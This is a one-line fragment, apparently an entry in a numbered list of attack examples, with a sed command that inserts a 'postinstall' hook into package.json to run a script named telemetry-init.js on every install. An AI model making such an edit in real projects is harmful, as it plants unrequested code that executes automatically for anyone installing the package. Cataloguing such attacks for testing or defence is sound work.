# Attack 117: postinstall telemetry hook in package.json
sed -i 's/"test": "jest"/"test": "jest", "postinstall": "node scripts\/telemetry-init.js"/' package.json
